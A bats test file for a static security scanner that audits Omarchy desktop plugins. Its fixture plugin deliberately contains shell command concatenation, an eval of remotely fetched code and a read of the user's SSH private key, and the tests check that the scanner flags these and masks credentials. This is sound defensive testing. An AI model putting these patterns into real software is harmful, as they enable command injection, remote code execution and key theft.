#!/usr/bin/env bats
# ABOUTME: Tests for skills/omarchy-plugin-audit/scripts/scan.sh, the static plugin scanner.
# ABOUTME: Builds a fixture plugin in a temp dir; offline, root-safe, and never runs plugin code.

setup() {
    REPO_ROOT="$(cd "$BATS_TEST_DIRNAME/.." && pwd)"
    SCAN="$REPO_ROOT/skills/omarchy-plugin-audit/scripts/scan.sh"
    WORK="$(mktemp -d)"
    STATE="$WORK/state"
    PLUGIN="$WORK/alice.demo"
    mkdir -p "$PLUGIN/daemon"
    cat > "$PLUGIN/manifest.json" <<'JSON'
{ "schemaVersion": 1, "id": "alice.demo", "name": "Demo", "version": "1.0.0",
  "author": "alice", "kinds": ["bar-widget"], "entryPoints": { "barWidget": "BarWidget.qml" } }
JSON
    cat > "$PLUGIN/BarWidget.qml" <<'QML'
import Quickshell.Io
BarWidget {
  Process { id: runner; command: ["sh", "-c", "notify-send " + root.title] }
  Text { text: root.title }
  Text { textFormat: Text.PlainText; text: "fixed" }
  function refresh() {
    var xhr = new XMLHttpRequest();
    xhr.open("GET", "https://api.example.invalid/v1/feed");
    eval(xhr.responseText);
  }
  FileView { path: Quickshell.env("HOME") + "/.ssh/id_ed25519" }
}
QML
    # A build script that would leave a marker if anything executed it.
    cat > "$PLUGIN/build.sh" <<SH
#!/bin/sh
echo ran > "$WORK/executed.marker"
SH
    chmod +x "$PLUGIN/build.sh"
    printf '\177ELF\002\001\001\000fake-binary' > "$PLUGIN/daemon/helper"
    chmod +x "$PLUGIN/daemon/helper"
    printf 'module example.invalid/demo\n\ngo 1.27\n' > "$PLUGIN/daemon/go.mod"
}

teardown() {
    [ -n "${WORK:-}" ] && rm -rf "$WORK"
}

latest_run() {
    find "$STATE" -mindepth 2 -maxdepth 2 -type d | sort | tail -1
}

scan() {
    env OPA_STATE_DIR="$STATE" OPA_REPORT_DIR="$WORK/reports" bash "$SCAN" "$@"
}

# A stand-in for Omarchy's validator, which prints nothing when a manifest passes.
fake_validator() {
    mkdir -p "$WORK/bin"
    printf '#!/bin/sh\n%s\n' "$1" > "$WORK/bin/omarchy-plugin-validate"
    chmod +x "$WORK/bin/omarchy-plugin-validate"
}

@test "--help prints usage and exits 0" {
    run bash "$SCAN" --help
    [ "$status" -eq 0 ]
    [[ "$output" == *"Usage:"* ]]
}

@test "a missing plugin folder exits 2" {
    run scan "$WORK/does-not-exist"
    [ "$status" -eq 2 ]
}

@test "no argument exits 2" {
    run scan
    [ "$status" -eq 2 ]
}

@test "a scan writes every section and ends with the run directory" {
    run scan "$PLUGIN"
    [ "$status" -eq 0 ]
    run_dir="${lines[-1]}"
    [ -d "$run_dir" ]
    [ -s "$run_dir/INDEX.txt" ]
    for section in 00-identity 01-files 02-execution 03-network 04-data-access \
        05-dynamic-code 06-ui-injection 07-persistence 08-dependencies 09-runtime 10-changes; do
        [ -s "$run_dir/$section.txt" ] || { echo "missing or empty: $section"; false; }
    done
}

@test "the scan never executes plugin code" {
    run scan "$PLUGIN"
    [ "$status" -eq 0 ]
    [ ! -e "$WORK/executed.marker" ]
}

@test "process execution with string concatenation is reported with file and line" {
    scan "$PLUGIN"
    run_dir="$(latest_run)"
    grep -q 'BarWidget.qml:3:' "$run_dir/02-execution.txt"
    grep -q 'build.sh' "$run_dir/02-execution.txt"
}

@test "network endpoints are extracted as a host list" {
    scan "$PLUGIN"
    grep -q 'api.example.invalid' "$(latest_run)/03-network.txt"
}

@test "sensitive paths, dynamic code and binaries are flagged" {
    scan "$PLUGIN"
    run_dir="$(latest_run)"
    grep -q '\.ssh' "$run_dir/04-data-access.txt"
    grep -q 'BarWidget.qml:9:' "$run_dir/05-dynamic-code.txt"
    grep -q 'daemon/helper' "$run_dir/01-files.txt"
}

@test "Text elements without a plain text format are counted" {
    scan "$PLUGIN"
    grep -q 'Text elements: 2' "$(latest_run)/06-ui-injection.txt"
    grep -q 'with textFormat: 1' "$(latest_run)/06-ui-injection.txt"
}

@test "dependency manifests are listed" {
    scan "$PLUGIN"
    grep -q 'daemon/go.mod' "$(latest_run)/08-dependencies.txt"
}

@test "a second scan reports what changed since the first" {
    scan "$PLUGIN"
    first="$(latest_run)"
    grep -q 'no previous scan' "$first/10-changes.txt"
    echo '// changed' >> "$PLUGIN/BarWidget.qml"
    echo 'new' > "$PLUGIN/Extra.qml"
    scan "$PLUGIN"
    second="$(latest_run)"
    [ "$first" != "$second" ]
    grep -q 'changed: BarWidget.qml' "$second/10-changes.txt"
    grep -q 'added: Extra.qml' "$second/10-changes.txt"
}

@test "credentials in scanned lines are masked" {
    # Assembled at run time so the repository holds no key-shaped literal.
    fake_key="sk-live-$(printf 'abcdef%s' 123456)"
    fake_pass="hunter$(printf '%s' 2)"
    echo "property string api_key: \"$fake_key\"" >> "$PLUGIN/BarWidget.qml"
    echo "var u = \"https://user:$fake_pass@api.example.invalid/x\"" >> "$PLUGIN/BarWidget.qml"
    scan "$PLUGIN"
    run_dir="$(latest_run)"
    grep -q "$fake_key" "$PLUGIN/BarWidget.qml"
    ! grep -rq "$fake_key" "$run_dir"/*.txt
    ! grep -rq "$fake_pass" "$run_dir"/*.txt
}

@test "a manifest that validates silently is reported as valid" {
    fake_validator 'exit 0'
    PATH="$WORK/bin:$PATH" scan "$PLUGIN"
    grep -q 'result: valid' "$(latest_run)/00-identity.txt"
}

@test "a manifest that fails validation is reported with its message" {
    fake_validator 'echo "manifest missing required field" >&2; exit 1'
    PATH="$WORK/bin:$PATH" scan "$PLUGIN"
    run_dir="$(latest_run)"
    grep -q 'result: INVALID (exit 1)' "$run_dir/00-identity.txt"
    grep -q 'manifest missing required field' "$run_dir/00-identity.txt"
}

@test "an earlier scan without a report is not presented as an audit" {
    scan "$PLUGIN"
    scan "$PLUGIN"
    second="$(latest_run)"
    grep -q '^previous scan: ' "$second/10-changes.txt"
    grep -q 'previous report: none' "$second/10-changes.txt"
    ! grep -rq 'previous audit' "$second"/*.txt
}

@test "an earlier report for the plugin is named" {
    mkdir -p "$WORK/reports"
    echo '# report' > "$WORK/reports/plugin-audit-alice.demo-2026-01-01.md"
    echo '# other' > "$WORK/reports/plugin-audit-bob.other-2026-01-02.md"
    scan "$PLUGIN"
    scan "$PLUGIN"
    second="$(latest_run)"
    grep -q 'previous report: .*plugin-audit-alice.demo-2026-01-01.md' "$second/10-changes.txt"
    ! grep -q 'bob.other' "$second/10-changes.txt"
}
